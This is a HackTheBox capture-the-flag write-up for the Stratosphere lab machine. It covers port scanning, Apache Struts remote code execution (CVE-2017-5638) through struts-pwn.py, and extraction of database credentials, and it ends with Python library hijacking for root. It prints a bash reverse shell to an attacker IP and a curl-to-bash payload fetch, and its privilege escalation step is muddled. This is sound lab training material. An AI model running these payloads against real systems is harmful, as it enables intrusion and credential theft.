---
title: "Stratosphere HackTheBox Writeup: Apache Struts RCE and Python Hijacking"
description: >-
  Stratosphere HackTheBox Medium Linux machine writeup covering Apache Struts
  Exploitation (CVE-2017-5638), Python Library Hijacking (Privilege Escalation),
  with practical enumeration, exploitation, foo
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - medium
  - stratosphere
  - apache-struts-exploitation-cve-2017-5638
  - python-library-hijacking-privilege-escalation
  - penetration-testing
  - privilege-escalation
---

# Stratosphere

{% embed url="https://app.hackthebox.com/machines/437" %}

{% hint style="warning" %}
**Skills:**

* Apache Struts Exploitation (CVE-2017-5638)
* Python Library Hijacking (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2902).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/{55758936-53EA-4B91-A327-C3254EC4ACCA}.png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.64 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{C62FEA8F-BEBD-4877-9A8F-F581D136A474}.png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with ExtractPorts (**&#x32;2.80.808&#x30;**)**

Using the extractPorts function to in a concise format display open ports and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/{67BA7538-04E1-4850-AE4A-67C144CCD61C}.png" alt="" width="563"><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Using Nmap to scan the version of ports and extract information in the "targeted" file

```bash
nmap -sCV -p22,80,8080 10.10.10.64 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{86A74FBD-4E5E-4AC8-9AED-D3C902101424}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{41D954D6-ADEE-408F-B7EC-6A5EB45F634E}.png" alt=""><figcaption></figcaption></figure>

### /_/Exploration of web services (Ports 80 and 8080) //_

Ports 80 and 8080 host the same website.

<figure><img src="../../../.gitbook/assets/image (2905).png" alt=""><figcaption></figcaption></figure>

### Fuzzing with **Gobuster**

We launch `Gobuster` to search for interesting directories

{% code overflow="wrap" %}
```bash
gobuster dir -u http://10.10.10.64/ -b 404,400 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100 -r
```
{% endcode %}

We discover the following roads:

* `/manager` - Interface Tomcat Manager
* `/monitoring` - Monitoring section

<figure><img src="../../../.gitbook/assets/{2F68200E-1F15-43F1-A4C8-9572F3747869}.png" alt=""><figcaption></figcaption></figure>

### Manager - Tomcat :

<figure><img src="../../../.gitbook/assets/{1D0A485B-2336-49BA-B30F-E304C82639F0}.png" alt=""><figcaption></figcaption></figure>

### Monitoring:

<figure><img src="../../../.gitbook/assets/{4C67C974-A428-471D-A62D-E4EF632A7914}.png" alt=""><figcaption></figcaption></figure>

## Apache Struts Exploitation (CVE-2017-5638)

#### **Exploration of the Monitoring Directory**

By trying to register, we get an error message. We also observe an extension `.action`, potentially indicating an application based on Apache Struts

<figure><img src="../../../.gitbook/assets/{20273D54-7E9E-45FA-AA7F-526C260A48B5}.png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/mazen160/struts-pwn" %}

We use `struts-pwn.py` to test remote command execution:

```bash
python struts-pwn.py -u http://10.10.10.64/Monitoring/example/Register.action -c 'id'
```

Command works, confirming vulnerability.

<figure><img src="../../../.gitbook/assets/{0454A05B-892C-4307-96FA-8C9932C77B9F}.png" alt=""><figcaption></figcaption></figure>

#### **Shell inverted**

1. Listening with Netcat:

```bash
nc -nvlp 443
```

2. Creating a `index.html` file containing our shell reverse:

```
#!/bin/bash
bash -i >& /dev/tcp/10.10.14.69/443 0>&1
```

3. Hosting the file with a Python web server:

```
python3 -m http.server 8080
```

4. Run the shell reverse via exploit:

{% code overflow="wrap" %}
```bash
python struts-pwn.py -u http://10.10.10.64/Monitoring/example/Register.action -c 'curl http://10.10.14.69:8080 | bash'
```
{% endcode %}

Unfortunately, this approach fails.

### **Sensitive Information Extraction**

We list the files on the server:

<figure><img src="../../../.gitbook/assets/{C9C15334-D68D-4CA7-95AB-C5FF3BA963CE}.png" alt=""><figcaption></figcaption></figure>

We discover a `db_connect` file. By posting it, we get credentials:

{% code overflow="wrap" %}
```bash
python struts-pwn.py -u http://10.10.10.64/Monitoring/example/Register.action -c 'ls -l'
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{32BEEAD2-623F-4433-AA0E-AB8247329423}.png" alt=""><figcaption></figcaption></figure>

The information recovered from mysql credentials:

{% code overflow="wrap" %}
```bash
python struts-pwn.py -u http://10.10.10.64/Monitoring/example/Register.action -c 'cat db_connect'
```
{% endcode %}

* user: ssn/\_admin / admin
* pass=AWs64@on/\*& / admin

<figure><img src="../../../.gitbook/assets/{181FE3A3-E633-4BE4-B255-18DC1364214D}.png" alt=""><figcaption></figcaption></figure>

### Extraction info - mysqlshow

#### **Enumeration of databases**

We use `mysqlshow` to list the databases accessible with the user `admin` by exploiting a Struts vulnerability via `struts-pwn.py`:

{% code overflow="wrap" %}
```bash
python struts-pwn.py -u "http://10.10.10.64/Monitoring/example/Register.action" -c "mysqlshow -u admin -padmin"
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{802F7D72-B20A-49E0-B1E1-8359CEB81371}.png" alt=""><figcaption></figcaption></figure>

This allows us to identify the database **users**.

#### **Summary of tables**

Then we list the tables from the base **users**:

{% code overflow="wrap" %}
```bash
python struts-pwn.py -u "http://10.10.10.64/Monitoring/example/Register.action" -c "mysqlshow -u admin -padmin users
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{1843F9B8-C4AF-413B-9D7F-6F2F32143D08}.png" alt=""><figcaption></figcaption></figure>

#### **Enumeration of columns and extraction of credentials**

We now list the columns of the table **accounts** and try to extract its contents

{% code overflow="wrap" %}
```bash
python struts-pwn.py -u "http://10.10.10.64/Monitoring/example/Register.action" -c "mysqlshow -u admin -padmin users accounts"
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{73E1AE99-65F5-4389-B5A9-6548065C6767}.png" alt=""><figcaption></figcaption></figure>

We obtain the following information:

* **Username**: `richard`
* **Password**: `9tc*rhKuG5TyXvUJOrE^5CK7k`

{% code overflow="wrap" %}
```bash
python struts-pwn.py -u "http://10.10.10.64/Monitoring/example/Register.action" -c 'mysql -u admin -padmin -e "Select * from accounts" users'
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{4F5EB68F-B655-4B17-865C-5E1441A82C07}.png" alt=""><figcaption></figcaption></figure>

We use the information found to connect to SSH on the target machine:

```bash
ssh richard@10.10.10.64
```

<figure><img src="../../../.gitbook/assets/{F1C36E50-38E8-496A-98F5-2B8ADA8558E2}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/{C790783B-58F8-400E-81D6-1D6375AC5C52}.png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### Python Library Hijacking Privilege Escalation

First, you run the following command to list the `sudo` rights:

<figure><img src="../../../.gitbook/assets/{4966A624-1275-4984-9970-5263FFB0D2DC}.png" alt=""><figcaption></figcaption></figure>

We note that we have permission to run a Python script as `root`:

```bash
(ALL) NOPASSWD: /usr/bin/python3.7 /home/richard/test.py
```

<figure><img src="../../../.gitbook/assets/image (2906).png" alt=""><figcaption></figcaption></figure>

By analyzing the `/home/richard/test.py` script, one observes that it imports a module without specifying its absolute path, for example:

```
import os
os.system("bash")
```

Then we run the script as `root`:

```bash
sudo /usr/bin/python3.7 /home/richard/test.py
```

* Once the script is launched, our malicious version of `hashlib.py` is loaded, running a shell with `root` privileges.

<figure><img src="../../../.gitbook/assets/{F4309C12-1280-48D9-88C6-2E1331EAE2D9}.png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/{5E759E12-EA51-4B6F-8ECC-3A74F5438C60}.png" alt="" width="546"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{3FAD7DA9-A5F4-4B29-8A8E-0F8743F2C948}.png" alt="" width="375"><figcaption></figcaption></figure>
